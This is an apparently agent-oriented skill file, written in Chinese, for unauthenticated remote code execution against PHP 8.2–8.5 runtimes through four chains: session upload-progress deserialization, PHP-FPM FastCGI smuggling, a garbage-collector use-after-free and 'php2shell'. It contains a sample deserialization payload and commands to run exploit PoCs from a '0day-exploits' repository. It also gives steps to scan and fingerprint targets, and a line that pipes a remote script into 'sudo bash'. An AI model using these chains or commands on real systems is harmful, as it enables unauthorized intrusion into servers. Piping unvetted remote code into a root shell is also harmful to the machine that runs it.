---
name: php-runtime-rce-2026
aliases: ["php运行时还能打通不", "session那条链能RCE吗", "fpm那条运行时链怎么打", "uaf能把php打崩吗"]
description: "Use when 目标跑 PHP（2026 运行时链：session/FPM/UAF）。"
version: 1.0.0
tags: [php, php-8-2, php-8-3, php-8-4, php-8-5, session-upload-progress, rfc1867, serialize-handler-mismatch, session-serialize-handler-mismatch, php-handler-split, labgadget, multipart-file-start, upload-progress-key, unserialize, php-fpm, fastcgi, request-smuggling, fcgi-read-request, magic-method, uaf, cwe-416, cwe-502, cwe-444, php2shell, phpaftershell, cve-2026-12671, rce, unauth, wordpress, opencart, hestiacp]
---

# PHP 2026 运行时 RCE 链

```
四条不同入口，都是「不需要应用层洞，直接打 PHP 本体」
PHP 8.2 ≤8.2.35 · 8.3 ≤8.3.36 · 8.4 ≤8.4.27 · 8.5 ≤8.5.12（早期补丁前）
后来 8.5.13/8.4.28/8.3.37/8.2.36 又补了一轮
```

## 链A：Session Upload Progress 序列化处理器不匹配（未认证 RCE）

**根因代码路径：**
```
php-src/ext/session/session.c        php-src/main/rfc1867.c
─────────────────────────────          ──────────────────────
php_session_rfc1867_callback()         MULTIPART_EVENT_FILE_START
  └─ php_rinit_session(0)              → 写 upload_progress_<key>
```

**核心矛盾：** `upload_progress` 键的写入用一套编码，`php` 序列化 handler 读回时用另一套。
于是键里可以塞 `|` 分隔符，让 `php` handler 从这里裂开，后面全部当序列化数据反序列化。

**payload 形态（真实测试过的）：**
```
a:1:{s:56:"upload_progress_|O:9:"LabGadget":1:{s:3:"cmd";s:2:"id";}";a:5:{s:10:"start_time";i:1792774742;…}}
                            ^
                            php handler 在这里 split，后面全被 unserialize
```

**前提：`session.upload_progress.enabled=1`（默认开）。**

```bash
cd TGSEC-Qtzuu/domains/0day-exploits/gh-2026-batch/LLCForge__CVE-2026-[PWD]
# 或 googlesky 同题那仓
python3 poc.py --help
```

## 链B：PHP-FPM FastCGI Request Smuggling（未认证 RCE）

```
php-fpm/fpm/fpm_main.c + sapi/fpm/fpm_fcgi.c
fcgi_read_request(fcgi_request *req)
  while (remaining > 0):
    n = safe_read(req->fd, &record, sizeof(fcgi_header))
    // 边界未校验 → 长度字段可超实际 → 后续 record 被当成 header 解析
```

**影响 PHP 8.2+。** 前置：能直连 FPM（9000 端口或 nginx `fastcgi_pass` 可注入）。

```bash
# 看 FPM 是否裸奔
nmap -Pn -p 9000 TARGET
curl -s --unix-socket /run/php/php8.3-fpm.sock http://localhost/status
```

## 链C：Magic Method Backtrace UAF（RCE）

```
Zend/zend_gc.c
gc_collect_cycles()
  for each cycle root in GC buffer:
    zend_gc_possible_root_free(root)      // 释放对象
    if root->handlers->get_debug_info:    // ← 释放后仍解引用！CWE-416
```

**触发：** 构造循环引用对象，其 `__debugInfo` 触发回溯。

## 链D：php2shell / phpAfterShell（核心级）

```
上游 2026-10-21 修了 CVE-2026-12671 等一批（8.5.12/8.4.27/8.3.36/8.2.35）
2026-11-19 又发 8.5.13/8.4.28/8.3.37/8.2.36 正式关掉 session.upload_progress 这条路
老 PHP（5.4–8.1）+ OpenCart / HestiaCP 有紧急 backport
```

```bash
# 补丁仓库自带检测脚本
cd TGSEC-Qtzuu/domains/0day-exploits/gh-2026-batch/Anton-Barinov__php2shell-patches
cat README.md | head -40
./php2shell-check --help 2>/dev/null || curl -fsSL https://raw.githubusercontent.com/Anton-Barinov/php2shell-patches/main/php2shell-check | sudo bash
```

## 指纹与判据

```bash
# 版本（这三个地方任取）
curl -sI https://TARGET/ | grep -i x-powered-by     # PHP/8.3.36
# phpinfo 泄露
curl -s https://TARGET/phpinfo.php | grep -i 'PHP Version'
# 报错页 footer
curl -s https://TARGET/nonexist | grep -oE 'PHP/[0-9.]+'
```

```
L1  PHP 版本在受影响区间                 → 面在
L2  session.upload_progress.enabled=1   → 链A 可用（默认开，除非关）
L3  poc 运行后回连/回显                → RCE
```

## 坑

- **链A 要求 session 存储可写、且你能控制 session id。** 有 WAF 会拦 payload 里的 `|`。
- 链B 要求 FPM 端口或 socket 可达；绝大多数情况下被 nginx 包着，只能从内网打。
- 链C/D 都是内存破坏，需要精确堆布局，**别当一条 curl 就能打的东西**。
- PHP 版本报出来是 8.3.36 不代表一定能打——发行版会 backport 部分修复。

## 关联

`php-framework-pentest`、`php-2026-11-critical-wave`、`cve-php2shell`、`wordpress-plugin-1day-pack-2026`。
